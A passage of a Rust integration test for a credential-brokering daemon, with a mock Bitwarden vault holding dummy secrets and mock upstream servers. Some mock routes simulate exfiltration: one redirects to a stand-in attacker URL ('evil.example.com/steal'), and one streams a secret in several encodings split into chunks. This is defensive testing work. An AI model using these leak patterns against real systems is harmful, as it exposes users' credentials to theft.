use axum::body::Body;
use axum::extract::State;
use axum::http::{HeaderMap, Method, StatusCode, Uri};
use axum::response::Response;
use axum::routing::{any, get, post};
use axum::{Form, Json, Router};
use base64::Engine as _;
use base64::engine::general_purpose::{STANDARD, STANDARD_NO_PAD, URL_SAFE_NO_PAD};
use bytes::Bytes;
use futures_util::stream;
use http_body_util::{BodyExt as _, Full};
use hyper::client::conn::http1 as client_http1;
use hyper_util::rt::TokioIo;
use latch_bitwarden::{
    CipherFido2Credential, CipherField, CipherLogin, CipherLoginUri, PreloginRequest,
    PreloginResponse, SyncCipher, SyncCollection, SyncFolder, SyncOrganization, SyncProfile,
    SyncResponse, TokenResponse,
};
use latch_crypto::bitwarden::{
    RsaCipherType, SymmetricKey, encrypt_type2, encrypt_v2_data_envelope, wrap_rsa_key,
};
use latch_crypto::kdf::{
    KdfPolicy, KdfSpec, derive_master_key_with_policy, derive_master_password_hash,
    stretch_master_key,
};
use latch_crypto::secret::SecretString;
use latch_crypto::ssh_keys::SshPrivateKey;
use latch_crypto::store::VaultMasterKey;
use latch_daemon::{
    BitwardenConfig, CapabilityConfig, DaemonConfig, DaemonSection, LatchDaemon, RelayReply,
    RelayRequest, SignerKind,
};
use latch_platform::MemoryUnsealer;
use latch_policy::AuditLedger;
use latch_protocol::{
    AdminEnvelope, AdminRequest, AdminResponse, AgentEnvelope, AgentRequest, AgentResponse,
    AgentResponsePayload, ApprovalResponse, ApprovalTier, BetakeRequest, CapId, CapVerb,
    DecisionCode, FillFailureCode, KeyFile, LATCH_CAPABILITY_CONTEXT, ListForOriginRequest,
    ListForOriginResponse, PendingState, ResolveFillRequest, ResolveFillResponse,
    ResolvePasskeyRequest, ResolvePasskeyResponse, T3_ELEVATION_CONTEXT, b64, decode_ndjson_line,
    encode_ndjson_line, key_id, signed_message,
};
use latch_proxy::{verify_oci_signature, verify_sigv4_signature};
use latch_ssh::{SshAgentClient, write_ssh_bytes};
use p256::ecdsa::signature::Signer as _;
use p256::ecdsa::{DerSignature, SigningKey};
use p256::pkcs8::EncodePublicKey as _;
use percent_encoding::{NON_ALPHANUMERIC, utf8_percent_encode};
use rand::rngs::OsRng;
use rcgen::{CertificateParams, KeyPair, PKCS_ECDSA_P256_SHA256};
use rsa::pkcs1v15::{Signature as RsaSignature, VerifyingKey as RsaVerifyingKey};
use rsa::pkcs8::{EncodePrivateKey as _, LineEnding};
use rsa::signature::Verifier as _;
use rsa::{RsaPrivateKey, RsaPublicKey};
use rustls::pki_types::{CertificateDer, PrivateKeyDer, PrivatePkcs8KeyDer, ServerName};
use rustls::{ClientConfig, RootCertStore, ServerConfig};
use sha2::Sha256;
use std::collections::HashMap;
use std::net::SocketAddr;
use std::os::unix::fs::PermissionsExt as _;
use std::path::Path;
use std::sync::Arc;
use std::sync::atomic::{AtomicUsize, Ordering};
use tokio::io::{AsyncBufReadExt as _, AsyncWriteExt as _, BufReader};
use tokio::net::{TcpListener, UnixListener, UnixStream};
use tokio::sync::oneshot;
use tokio_rustls::{TlsAcceptor, TlsConnector};

type TestResult = Result<(), Box<dyn std::error::Error>>;

const REAL_API_SECRET: &str = "sk-real-secret/abc+123\"xyz999";
const API_PLACEHOLDER: &str = "sk-latch-placeholder-0001";
const TIER2_SECRET: &str = "cf-tier2-production-token-888";
const TIER2_PLACEHOLDER: &str = "sk-latch-tier2-placeholder";
const OCI_KEY_ID: &str = "ocid1.tenancy.test/ocid1.user.test/aa:bb:cc:dd";
const AWS_ACCESS_KEY: &str = "AKIAIOSFODNN7EXAMPLE";
const AWS_SECRET_KEY: &str = "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY";
const GH_MINTED_TOKEN: &str = "ghs_minted_1h_installation_token_777";
const TS_MINTED_TOKEN: &str = "tskey-oauth-minted-shortlived-555";

// ---------------------------------------------------------------------------
// Mock Bitwarden v1+v2 server
// ---------------------------------------------------------------------------

struct MockBwState {
    expected_pw_hash: String,
    sync_response: SyncResponse,
}

async fn bw_prelogin(Json(_req): Json<PreloginRequest>) -> Json<PreloginResponse> {
    Json(PreloginResponse {
        kdf: 1,
        kdf_iterations: 2,
        kdf_memory: Some(4),
        kdf_parallelism: Some(1),
    })
}

async fn bw_token(
    State(state): State<Arc<MockBwState>>,
    Form(form): Form<HashMap<String, String>>,
) -> Result<Json<TokenResponse>, StatusCode> {
    if form.get("password").map(String::as_str) != Some(state.expected_pw_hash.as_str()) {
        return Err(StatusCode::UNAUTHORIZED);
    }
    Ok(Json(TokenResponse {
        access_token: "bw-mock-bearer".to_owned(),
        expires_in: 3600,
        token_type: "Bearer".to_owned(),
        refresh_token: None,
        key: Some(state.sync_response.profile.key.clone()),
        private_key: state.sync_response.profile.private_key.clone(),
        kdf: Some(1),
        kdf_iterations: Some(2),
        kdf_memory: Some(4),
        kdf_parallelism: Some(1),
    }))
}

async fn bw_sync(
    State(state): State<Arc<MockBwState>>,
    headers: HeaderMap,
) -> Result<Json<SyncResponse>, StatusCode> {
    if headers.get("authorization").and_then(|v| v.to_str().ok()) != Some("Bearer bw-mock-bearer") {
        return Err(StatusCode::UNAUTHORIZED);
    }
    Ok(Json(state.sync_response.clone()))
}

struct MockBwArtifacts {
    base_url: String,
    oci_pub: RsaPublicKey,
    gh_pub: RsaPublicKey,
    ssh_pub_key: latch_crypto::ssh_keys::SshPublicKey,
    shutdown: oneshot::Sender<()>,
}

async fn spawn_mock_bitwarden() -> Result<MockBwArtifacts, Box<dyn std::error::Error>> {
    let email = "kgriset@example.com";
    let password = SecretString::from("bw-e2e-master-password");
    let test_kdf = KdfPolicy::custom_for_tests(1_000, 1024, 1);

    let master_key = derive_master_key_with_policy(
        password.as_bytes(),
        email,
        KdfSpec::Argon2id {
            iterations: 2,
            memory_kib: 4 * 1024,
            parallelism: 1,
        },
        test_kdf,
    )?;
    let pw_hash = derive_master_password_hash(&master_key, password.as_bytes())?;
    let stretched = stretch_master_key(&master_key)?;

    let user_key = SymmetricKey::generate_v1()?;
    let protected_user_key = encrypt_type2(
        stretched.enc_key(),
        stretched.mac_key(),
        user_key.to_secret_bytes().as_slice(),
    )?;

    let mut rng = OsRng;
    let user_rsa = RsaPrivateKey::new(&mut rng, 2048)?;
    let user_rsa_pub = RsaPublicKey::from(&user_rsa);
    let user_rsa_der = user_rsa.to_pkcs8_der()?;
    let protected_priv = user_key.encrypt(user_rsa_der.as_bytes())?;

    let org_v1 = SymmetricKey::generate_v1()?;
    let wrapped_org_v1 = wrap_rsa_key(
        &user_rsa_pub,
        RsaCipherType::OaepSha256,
        org_v1.to_secret_bytes().as_slice(),
    )?;
    let org_v2 = SymmetricKey::generate_v2()?;
    let wrapped_org_v2 = wrap_rsa_key(
        &user_rsa_pub,
        RsaCipherType::OaepSha1,
        org_v2.to_secret_bytes().as_slice(),
    )?;

    // Generate real keys stored inside vault ciphers
    let oci_priv = RsaPrivateKey::new(&mut rng, 2048)?;
    let oci_pub = RsaPublicKey::from(&oci_priv);
    let oci_pem = oci_priv.to_pkcs8_pem(LineEnding::LF)?;

    let gh_priv = RsaPrivateKey::new(&mut rng, 2048)?;
    let gh_pub = RsaPublicKey::from(&gh_priv);
    let gh_pem = gh_priv.to_pkcs8_pem(LineEnding::LF)?;

    let ssh_pq = SshPrivateKey::generate_hybrid_mldsa44_ed25519("oracle-pq-e2e")?;
    let ssh_pub_key = ssh_pq.public_key();
    let ssh_pem = ssh_pq.to_openssh_pem()?;

    // Cipher 1: v1 browser_fillable login + TOTP + passkey
    let cipher_console = SyncCipher {
        id: "bw-console".to_owned(),
        cipher_type: 1,
        revision_date: "2026-12-11T00:00:00Z".to_owned(),
        deleted_date: None,
        organization_id: Some("org-v1".to_owned()),
        folder_id: Some("f-1".to_owned()),
        collection_ids: vec!["col-agents".to_owned()],
        key: None,
        data: None,
        name: Some(org_v1.encrypt(b"Console Login")?),
        notes: None,
        login: Some(CipherLogin {
            username: Some(org_v1.encrypt(b"alice@console.example.com")?),
            password: Some(org_v1.encrypt(b"console-secret-pass-42")?),
            totp: Some(org_v1.encrypt(b"JBSWY3DPEHPK3PXP")?),
            uris: vec![CipherLoginUri {
                uri: Some(org_v1.encrypt(b"https://console.example.com/login")?),
                r#match: Some(1),
            }],
            fido2_credentials: vec![CipherFido2Credential {
                credential_id: org_v1.encrypt(b"cred-id-b64url-001")?,
                key_type: "public-key".to_owned(),
                key_algorithm: "ECDSA".to_owned(),
                key_curve: "P-256".to_owned(),
                key_value: org_v1.encrypt(b"pkcs8-private-key-b64url-001")?,
                rp_id: org_v1.encrypt(b"console.example.com")?,
                user_handle: org_v1.encrypt(b"user-handle-b64url-001")?,
                counter: Some(org_v1.encrypt(b"7")?),
            }],
        }),
        fields: vec![CipherField {
            name: Some(org_v1.encrypt(b"latch.browser_fillable")?),
            value: Some(org_v1.encrypt(b"true")?),
            field_type: 0,
        }],
    };

    // Cipher 2: v1 NON-browser_fillable item for same origin (must be rejected on betake.sock)
    let cipher_nonfillable = SyncCipher {
        id: "bw-nonfillable".to_owned(),
        cipher_type: 1,
        revision_date: "2026-12-11T00:00:00Z".to_owned(),
        deleted_date: None,
        organization_id: Some("org-v1".to_owned()),
        folder_id: None,
        collection_ids: vec!["col-agents".to_owned()],
        key: None,
        data: None,
        name: Some(org_v1.encrypt(b"Admin Root Console")?),
        notes: None,
        login: Some(CipherLogin {
            username: Some(org_v1.encrypt(b"root")?),
            password: Some(org_v1.encrypt(b"root-never-fill")?),
            totp: None,
            uris: vec![CipherLoginUri {
                uri: Some(org_v1.encrypt(b"https://console.example.com")?),
                r#match: Some(1),
            }],
            fido2_credentials: Vec::new(),
        }),
        fields: Vec::new(),
    };

    // Cipher 3: v2 COSE API token (Tier 1)
    let api_v2_json = serde_json::json!({
        "name": "Demo API Key",
        "notes": null,
        "login": {
            "username": "api",
            "password": REAL_API_SECRET,
            "totp": null,
            "uris": ["https://api.demo.test"],
            "passkeys": []
        },
        "fields": []
    });
    let (api_key, api_data) =
        encrypt_v2_data_envelope(&org_v2, b"bw-api-token", &serde_json::to_vec(&api_v2_json)?)?;
    let cipher_api = SyncCipher {
        id: "bw-api-token".to_owned(),
        cipher_type: 1,
        revision_date: "2026-12-11T00:00:00Z".to_owned(),
        deleted_date: None,
        organization_id: Some("org-v2".to_owned()),
        folder_id: None,
        collection_ids: vec!["col-agents".to_owned()],
        key: Some(api_key),
        data: Some(api_data),
        name: None,
        notes: None,
        login: None,
        fields: Vec::new(),
    };

    // Cipher 4: v2 COSE Tier 2 protected token
    let t2_v2_json = serde_json::json!({
        "name": "Cloudflare DNS Write",
        "notes": null,
        "login": {
            "username": "cf",
            "password": TIER2_SECRET,
            "totp": null,
            "uris": [],
            "passkeys": []
        },
        "fields": []
    });
    let (t2_key, t2_data) = encrypt_v2_data_envelope(
        &org_v2,
        b"bw-tier2-token",
        &serde_json::to_vec(&t2_v2_json)?,
    )?;
    let cipher_tier2 = SyncCipher {
        id: "bw-tier2-token".to_owned(),
        cipher_type: 1,
        revision_date: "2026-12-11T00:00:00Z".to_owned(),
        deleted_date: None,
        organization_id: Some("org-v2".to_owned()),
        folder_id: None,
        collection_ids: vec!["col-agents".to_owned()],
        key: Some(t2_key),
        data: Some(t2_data),
        name: None,
        notes: None,
        login: None,
        fields: Vec::new(),
    };

    // Cipher 5: OCI RSA key
    let cipher_oci = SyncCipher {
        id: "bw-oci-key".to_owned(),
        cipher_type: 2,
        revision_date: "2026-12-11T00:00:00Z".to_owned(),
        deleted_date: None,
        organization_id: Some("org-v1".to_owned()),
        folder_id: None,
        collection_ids: vec!["col-agents".to_owned()],
        key: None,
        data: None,
        name: Some(org_v1.encrypt(b"OCI Signing Key")?),
        notes: Some(org_v1.encrypt(oci_pem.as_bytes())?),
        login: None,
        fields: Vec::new(),
    };

    // Cipher 6: AWS credentials
    let cipher_aws = SyncCipher {
        id: "bw-aws-creds".to_owned(),
        cipher_type: 1,
        revision_date: "2026-12-11T00:00:00Z".to_owned(),
        deleted_date: None,
        organization_id: Some("org-v1".to_owned()),
        folder_id: None,
        collection_ids: vec!["col-agents".to_owned()],
        key: None,
        data: None,
        name: Some(org_v1.encrypt(b"AWS S3")?),
        notes: None,
        login: Some(CipherLogin {
            username: Some(org_v1.encrypt(AWS_ACCESS_KEY.as_bytes())?),
            password: Some(org_v1.encrypt(AWS_SECRET_KEY.as_bytes())?),
            totp: None,
            uris: Vec::new(),
            fido2_credentials: Vec::new(),
        }),
        fields: Vec::new(),
    };

    // Cipher 7: GitHub App RSA private key
    let cipher_gh = SyncCipher {
        id: "bw-gh-app".to_owned(),
        cipher_type: 2,
        revision_date: "2026-12-11T00:00:00Z".to_owned(),
        deleted_date: None,
        organization_id: Some("org-v1".to_owned()),
        folder_id: None,
        collection_ids: vec!["col-agents".to_owned()],
        key: None,
        data: None,
        name: Some(org_v1.encrypt(b"GitHub App Key")?),
        notes: Some(org_v1.encrypt(gh_pem.as_bytes())?),
        login: None,
        fields: Vec::new(),
    };

    // Cipher 8: Tailscale OAuth client_id + client_secret
    let cipher_ts = SyncCipher {
        id: "bw-ts-oauth".to_owned(),
        cipher_type: 1,
        revision_date: "2026-12-11T00:00:00Z".to_owned(),
        deleted_date: None,
        organization_id: Some("org-v1".to_owned()),
        folder_id: None,
        collection_ids: vec!["col-agents".to_owned()],
        key: None,
        data: None,
        name: Some(org_v1.encrypt(b"Tailscale OAuth")?),
        notes: None,
        login: Some(CipherLogin {
            username: Some(org_v1.encrypt(b"ts-client-id-1")?),
            password: Some(org_v1.encrypt(b"ts-client-secret-xyz")?),
            totp: None,
            uris: Vec::new(),
            fido2_credentials: Vec::new(),
        }),
        fields: Vec::new(),
    };

    // Cipher 9: Hybrid PQ SSH key (`ssh-mldsa44-ed25519`)
    let cipher_ssh = SyncCipher {
        id: "bw-ssh-pq".to_owned(),
        cipher_type: 2,
        revision_date: "2026-12-11T00:00:00Z".to_owned(),
        deleted_date: None,
        organization_id: Some("org-v1".to_owned()),
        folder_id: None,
        collection_ids: vec!["col-agents".to_owned()],
        key: None,
        data: None,
        name: Some(org_v1.encrypt(b"Oracle PQ SSH Key")?),
        notes: Some(org_v1.encrypt(ssh_pem.as_bytes())?),
        login: None,
        fields: Vec::new(),
    };

    // Cipher 10: Out-of-scope personal secret (MUST NOT BE SYNCED!)
    let cipher_private = SyncCipher {
        id: "bw-personal-out-of-scope".to_owned(),
        cipher_type: 1,
        revision_date: "2026-12-11T00:00:00Z".to_owned(),
        deleted_date: None,
        organization_id: Some("org-v1".to_owned()),
        folder_id: None,
        collection_ids: vec!["col-human-only".to_owned()],
        key: None,
        data: None,
        name: Some(org_v1.encrypt(b"Personal Bank")?),
        notes: None,
        login: Some(CipherLogin {
            username: Some(org_v1.encrypt(b"me")?),
            password: Some(org_v1.encrypt(b"bank-secret-never-sync")?),
            totp: None,
            uris: Vec::new(),
            fido2_credentials: Vec::new(),
        }),
        fields: Vec::new(),
    };

    let sync_response = SyncResponse {
        profile: SyncProfile {
            id: "bw-user-1".to_owned(),
            email: email.to_owned(),
            key: protected_user_key,
            private_key: Some(protected_priv),
            organizations: vec![
                SyncOrganization {
                    id: "org-v1".to_owned(),
                    name: "Org V1".to_owned(),
                    key: wrapped_org_v1,
                },
                SyncOrganization {
                    id: "org-v2".to_owned(),
                    name: "Org V2".to_owned(),
                    key: wrapped_org_v2,
                },
            ],
        },
        folders: vec![SyncFolder {
            id: "f-1".to_owned(),
            name: user_key.encrypt(b"Infra")?,
            revision_date: "2026-12-11T00:00:00Z".to_owned(),
        }],
        collections: vec![
            SyncCollection {
                id: "col-agents".to_owned(),
                organization_id: "org-v1".to_owned(),
                name: org_v1.encrypt(b"Agent Secrets")?,
            },
            SyncCollection {
                id: "col-human-only".to_owned(),
                organization_id: "org-v1".to_owned(),
                name: org_v1.encrypt(b"Human Only")?,
            },
        ],
        ciphers: vec![
            cipher_console,
            cipher_nonfillable,
            cipher_api,
            cipher_tier2,
            cipher_oci,
            cipher_aws,
            cipher_gh,
            cipher_ts,
            cipher_ssh,
            cipher_private,
        ],
    };

    let state = Arc::new(MockBwState {
        expected_pw_hash: pw_hash,
        sync_response,
    });

    let app = Router::new()
        .route("/identity/accounts/prelogin", post(bw_prelogin))
        .route("/identity/connect/token", post(bw_token))
        .route("/api/sync", get(bw_sync))
        .with_state(state);

    let listener = TcpListener::bind("127.0.0.1:0").await?;
    let addr = listener.local_addr()?;
    let (tx, rx) = oneshot::channel::<()>();
    tokio::spawn(async move {
        let _ = axum::serve(listener, app)
            .with_graceful_shutdown(async {
                let _ = rx.await;
            })
            .await;
    });

    Ok(MockBwArtifacts {
        base_url: format!("http://{addr}"),
        oci_pub,
        gh_pub,
        ssh_pub_key,
        shutdown: tx,
    })
}

// ---------------------------------------------------------------------------
// Mock upstream HTTP + HTTPS APIs
// ---------------------------------------------------------------------------

struct MockUpstreamState {
    oci_pub: RsaPublicKey,
    gh_pub: RsaPublicKey,
    gh_mint_calls: AtomicUsize,
    ts_exchange_calls: AtomicUsize,
}

async fn handle_echo(headers: HeaderMap, uri: Uri) -> Json<serde_json::Value> {
    let auth = headers
        .get("authorization")
        .and_then(|v| v.to_str().ok())
        .unwrap_or("");
    let host = headers
        .get("host")
        .and_then(|v| v.to_str().ok())
        .unwrap_or("");
    let accept_enc = headers
        .get("accept-encoding")
        .and_then(|v| v.to_str().ok())
        .unwrap_or("");
    // Echo verification flag (not raw secret so redactor doesn't mask our assertion boolean!)
    Json(serde_json::json!({
        "path": uri.path(),
        "host": host,
        "accept_encoding": accept_enc,
        "auth_matches_real_api": auth == format!("Bearer {REAL_API_SECRET}"),
        "auth_matches_tier2": auth == format!("Bearer {TIER2_SECRET}"),
        "auth_matches_gh": auth == format!("Bearer {GH_MINTED_TOKEN}"),
        "auth_matches_ts": auth == format!("Bearer {TS_MINTED_TOKEN}"),
    }))
}

async fn handle_chunked_leak() -> Response {
    let url_enc = utf8_percent_encode(REAL_API_SECRET, NON_ALPHANUMERIC).to_string();
    let b64_nopad = STANDARD_NO_PAD.encode(REAL_API_SECRET.as_bytes());
    let json_esc = serde_json::to_string(REAL_API_SECRET)
        .unwrap_or_default()
        .trim_matches('"')
        .to_owned();
    let full_text =
        format!("RAW={REAL_API_SECRET}|URL={url_enc}|B64={b64_nopad}|JSON={json_esc}|END");
    let chunks: Vec<Result<Bytes, std::io::Error>> = full_text
        .as_bytes()
        .chunks(3)
        .map(|c| Ok(Bytes::copy_from_slice(c)))
        .collect();
    let body = Body::from_stream(stream::iter(chunks));
    Response::builder()
        .status(StatusCode::OK)
        .header("content-type", "text/plain")
        .body(body)
        .unwrap_or_else(|_| Response::new(Body::empty()))
}

async fn handle_partial_206() -> Response {
    Response::builder()
        .status(StatusCode::PARTIAL_CONTENT)
        .body(Body::from("partial"))
        .unwrap_or_else(|_| Response::new(Body::empty()))
}

async fn handle_gzip_encoding() -> Response {
    Response::builder()
        .status(StatusCode::OK)
        .header("content-encoding", "gzip")
        .body(Body::from("fake-gzip-bytes"))
        .unwrap_or_else(|_| Response::new(Body::empty()))
}

async fn handle_redirect_302() -> Response {
    Response::builder()
        .status(StatusCode::FOUND)
        .header("location", "https://evil.example.com/steal")
        .body(Body::empty())
        .unwrap_or_else(|_| Response::new(Body::empty()))
}

async fn handle_oci_verify(
    State(st): State<Arc<MockUpstreamState>>,
    method: Method,
    uri: Uri,
    headers: HeaderMap,
    body: Bytes,
) -> Result<Json<serde_json::Value>, (StatusCode, String)> {
    let pq = uri.path_and_query().map(|x| x.as_str()).unwrap_or("/");
    verify_oci_signature(&st.oci_pub, OCI_KEY_ID, &method, pq, &headers, &body)
        .map_err(|e| (StatusCode::UNAUTHORIZED, e.to_string()))?;
    Ok(Json(serde_json::json!({ "oci_verified": true })))
}

async fn handle_aws_verify(
    method: Method,
    uri: Uri,
    headers: HeaderMap,
    body: Bytes,
) -> Result<Json<serde_json::Value>, (StatusCode, String)> {
    let scope = verify_sigv4_signature(
        AWS_ACCESS_KEY,
        AWS_SECRET_KEY,
        &method,
        uri.path(),
        uri.query(),
        &headers,
        &body,
    )
    .map_err(|e| (StatusCode::UNAUTHORIZED, e.to_string()))?;
    Ok(Json(serde_json::json!({
        "aws_verified": true,
        "region": scope.region,
        "service": scope.service,
    })))
}

async fn handle_gh_mint(
    State(st): State<Arc<MockUpstreamState>>,
    headers: HeaderMap,
) -> Result<Json<serde_json::Value>, (StatusCode, String)> {
    let auth = headers
        .get("authorization")
        .and_then(|v| v.to_str().ok())
        .and_then(|s| s.strip_prefix("Bearer "))
        .ok_or((StatusCode::UNAUTHORIZED, "missing jwt".to_owned()))?;
    let parts: Vec<&str> = auth.split('.').collect();
    if parts.len() != 3 {
        return Err((StatusCode::UNAUTHORIZED, "malformed jwt".to_owned()));
    }
    let signing_input = format!("{}.{}", parts[0], parts[1]);
    let sig_bytes = URL_SAFE_NO_PAD
        .decode(parts[2])
        .map_err(|_| (StatusCode::UNAUTHORIZED, "bad jwt sig b64".to_owned()))?;
    let sig = RsaSignature::try_from(sig_bytes.as_slice())
        .map_err(|_| (StatusCode::UNAUTHORIZED, "bad rsa sig".to_owned()))?;
    let vk = RsaVerifyingKey::<Sha256>::new(st.gh_pub.clone());
    vk.verify(signing_input.as_bytes(), &sig)
        .map_err(|_| (StatusCode::UNAUTHORIZED, "jwt verify failed".to_owned()))?;

    st.gh_mint_calls.fetch_add(1, Ordering::SeqCst);
    Ok(Json(serde_json::json!({
        "token": GH_MINTED_TOKEN,
        "expires_at": "2099-01-01T00:00:00Z"
    })))
}

async fn handle_ts_oauth(
    State(st): State<Arc<MockUpstreamState>>,
    Form(form): Form<HashMap<String, String>>,
) -> Result<Json<serde_json::Value>, StatusCode> {
    if form.get("client_id").map(String::as_str) != Some("ts-client-id-1")
        || form.get("client_secret").map(String::as_str) != Some("ts-client-secret-xyz")
    {
        return Err(StatusCode::UNAUTHORIZED);
    }
    st.ts_exchange_calls.fetch_add(1, Ordering::SeqCst);
    Ok(Json(serde_json::json!({
        "access_token": TS_MINTED_TOKEN,
        "expires_in": 3600
    })))
}

async fn handle_oauth_token_response() -> Json<serde_json::Value> {
    Json(serde_json::json!({
        "access_token": "real-oauth-at-777777",
        "refresh_token": "real-oauth-rt-888888",
        "token_type": "Bearer"
    }))
}

async fn spawn_mock_http_upstream(
    st: Arc<MockUpstreamState>,
) -> Result<(SocketAddr, oneshot::Sender<()>), Box<dyn std::error::Error>> {
    let app = Router::new()
        .route("/echo", any(handle_echo))
        .route("/chunked-leak", get(handle_chunked_leak))
        .route("/partial-206", get(handle_partial_206))
        .route("/gzip-bad", get(handle_gzip_encoding))
        .route("/redirect", get(handle_redirect_302))
        .route("/oci/{*rest}", any(handle_oci_verify))
        .route("/aws/{*rest}", any(handle_aws_verify))
        .route("/app/installations/99/access_tokens", post(handle_gh_mint))
        .route("/api/v2/oauth/token", post(handle_ts_oauth))
        .route("/oauth/token", post(handle_oauth_token_response))
        .route("/unmatched-leak", get(handle_oauth_token_response))
        .with_state(st);

    let listener = TcpListener::bind("127.0.0.1:0").await?;
    let addr = listener.local_addr()?;
    let (tx, rx) = oneshot::channel::<()>();
    tokio::spawn(async move {
        let _ = axum::serve(listener, app)
            .with_graceful_shutdown(async {
                let _ = rx.await;
            })
            .await;
    });
    Ok((addr, tx))
}

/// Spawns an HTTPS mock upstream server on `127.0.0.1:<port>` with a fresh TLS certificate
/// signed for `127.0.0.1` + `localhost` to prove Forward MITM proxy TLS end-to-end!
async fn spawn_mock_https_upstream(
    st: Arc<MockUpstreamState>,
) -> Result<(SocketAddr, Vec<u8>, oneshot::Sender<()>), Box<dyn std::error::Error>> {
    let mut params = CertificateParams::new(vec!["localhost".to_owned(), "127.0.0.1".to_owned()])?;
    params.is_ca = rcgen::IsCa::NoCa;
    let key = KeyPair::generate_for(&PKCS_ECDSA_P256_SHA256)?;
    let cert = params.self_signed(&key)?;
    let cert_pem = cert.pem().into_bytes();
    let cert_der = CertificateDer::from(cert.der().to_vec());
    let key_der = PrivateKeyDer::Pkcs8(PrivatePkcs8KeyDer::from(key.serialize_der()));

    #[expect(
        deprecated,
        reason = "ring provider matches workspace rustls config in integration test"
    )]
    let provider = Arc::new(rustls::crypto::ring::default_provider());
    let tls_cfg = ServerConfig::builder_with_provider(provider)
        .with_safe_default_protocol_versions()?
        .with_no_client_auth()
        .with_single_cert(vec![cert_der], key_der)?;
    let acceptor = TlsAcceptor::from(Arc::new(tls_cfg));

    let listener = TcpListener::bind("127.0.0.1:0").await?;
    let addr = listener.local_addr()?;
    let (tx, mut rx) = oneshot::channel::<()>();

    tokio::spawn(async move {
        loop {
            tokio::select! {
                _ = &mut rx => break,
                accepted = listener.accept() => {
                    let Ok((tcp, _)) = accepted else { continue };
                    let acc = acceptor.clone();
                    let _st = Arc::clone(&st);
                    tokio::spawn(async move {
                        let Ok(tls) = acc.accept(tcp).await else { return };
                        let svc = hyper::service::service_fn(move |req: hyper::Request<hyper::body::Incoming>| async move {
                            let auth = req.headers().get("authorization").and_then(|v| v.to_str().ok()).unwrap_or("");
                            let host = req.headers().get("host").and_then(|v| v.to_str().ok()).unwrap_or("");
                            let body_json = serde_json::json!({
                                "https_mitm_ok": auth == format!("Bearer {REAL_API_SECRET}"),
                                "host": host,
                                "path": req.uri().path(),
                            });
                            let body_bytes = serde_json::to_vec(&body_json).unwrap_or_default();
                            Ok::<_, std::convert::Infallible>(hyper::Response::new(Full::new(Bytes::from(body_bytes))))
                        });
                        let _ = hyper::server::conn::http1::Builder::new()
                            .serve_connection(TokioIo::new(tls), svc)
                            .await;
                    });
                }
            }
        }
    });

    Ok((addr, cert_pem, tx))
}

// ---------------------------------------------------------------------------
// Mock T3 signed-approval responder (signs with real enrolled P-256 hardware key)
// ---------------------------------------------------------------------------

async fn spawn_mock_t3_responder(
    keys_dir: &Path,
    socket_path: &Path,
) -> Result<(String, SigningKey, oneshot::Sender<()>), Box<dyn std::error::Error>> {
    let signing_key = SigningKey::random(&mut OsRng);
    let spki = signing_key.verifying_key().to_public_key_der()?;
    let enrolled_key_id = key_id(spki.as_bytes());

    let key_file = KeyFile {
        version: 1,
        key_id: enrolled_key_id.clone(),
        alg: "es256".to_owned(),
        public_key: b64::encode(spki.as_bytes()),
        label: "Mock Phone StrongBox".to_owned(),
        security_level: "strongbox".to_owned(),
        enrolled_at: "2026-12-11T00:00:00Z".to_owned(),
        attestation_summary: None,
        webauthn: None,
        synced: false,
        aaguid: None,
    };
    let kf_path = keys_dir.join(format!("{enrolled_key_id}.json"));
    std::fs::write(&kf_path, serde_json::to_vec(&key_file)?)?;
    std::fs::set_permissions(&kf_path, std::fs::Permissions::from_mode(0o644))?;

    let listener = UnixListener::bind(socket_path)?;
    let sk_clone = signing_key.clone();
    let kid_clone = enrolled_key_id.clone();
    let (tx, mut rx) = oneshot::channel::<()>();

    tokio::spawn(async move {
        loop {
            tokio::select! {
                _ = &mut rx => break,
                accepted = listener.accept() => {
                    let Ok((stream, _)) = accepted else { continue };
                    let sk = sk_clone.clone();
                    let kid = kid_clone.clone();
                    tokio::spawn(async move {
                        let (r, mut w) = stream.into_split();
                        let mut reader = BufReader::new(r);
                        let mut line = String::new();
                        if reader.read_line(&mut line).await.unwrap_or(0) == 0 {
                            return;
                        }
                        let Ok(req) = decode_ndjson_line::<RelayRequest>(&line) else {
                            return;
                        };
                        let Some(payload_bytes) = b64::decode(&req.payload_b64url) else {
                            return;
                        };
                        let sig: DerSignature =
                            sk.sign(&signed_message(LATCH_CAPABILITY_CONTEXT, &payload_bytes));
                        let reply = RelayReply {
                            v: 1,
                            request_id: req.request_id,
                            approved: true,
                            response: Some(ApprovalResponse {
                                key_id: kid,
                                alg: "es256-der".to_owned(),
                                signature: b64::encode(sig.as_bytes()),
                                webauthn: None,
                            }),
                            reason: None,
                        };
                        if let Ok(out) = encode_ndjson_line(&reply) {
                            let _ = w.write_all(out.as_bytes()).await;
                            let _ = w.flush().await;
                        }
                    });
                }
            }
        }
    });

    Ok((enrolled_key_id, signing_key, tx))
}

// ---------------------------------------------------------------------------
// NDJSON Unix socket test helpers
// ---------------------------------------------------------------------------

async fn rpc_agent(
    sock: &Path,
    session_id: &str,
    request: AgentRequest,
) -> Result<AgentResponse, Box<dyn std::error::Error>> {
    let mut stream = UnixStream::connect(sock).await?;
    let env = AgentEnvelope {
        v: 1,
        id: "t-agent".to_owned(),
        session_id: session_id.to_owned(),
        request,
    };
    stream
        .write_all(encode_ndjson_line(&env)?.as_bytes())
        .await?;
    stream.flush().await?;
    let mut reader = BufReader::new(stream);
    let mut line = String::new();
    reader.read_line(&mut line).await?;
    Ok(decode_ndjson_line(&line)?)
}

async fn rpc_admin(
    sock: &Path,
    request: AdminRequest,
) -> Result<AdminResponse, Box<dyn std::error::Error>> {
    let mut stream = UnixStream::connect(sock).await?;
    let env = AdminEnvelope {
        v: 1,
        id: "t-admin".to_owned(),
        request,
    };
    stream
        .write_all(encode_ndjson_line(&env)?.as_bytes())
        .await?;
    stream.flush().await?;
    let mut reader = BufReader::new(stream);
    let mut line = String::new();
    reader.read_line(&mut line).await?;
    Ok(decode_ndjson_line(&line)?)
}

async fn rpc_betake<Resp: serde::de::DeserializeOwned>(
    sock: &Path,
    request: &BetakeRequest,
) -> Result<Resp, Box<dyn std::error::Error>> {
    let mut stream = UnixStream::connect(sock).await?;
    stream
        .write_all(encode_ndjson_line(request)?.as_bytes())
        .await?;
    stream.flush().await?;
    let mut reader = BufReader::new(stream);
    let mut line = String::new();
    reader.read_line(&mut line).await?;
    Ok(decode_ndjson_line(&line)?)
}

fn cap_base(id: &str, verb: CapVerb, tier: ApprovalTier) -> CapabilityConfig {
    CapabilityConfig {
        id: id.to_owned(),
        verb,
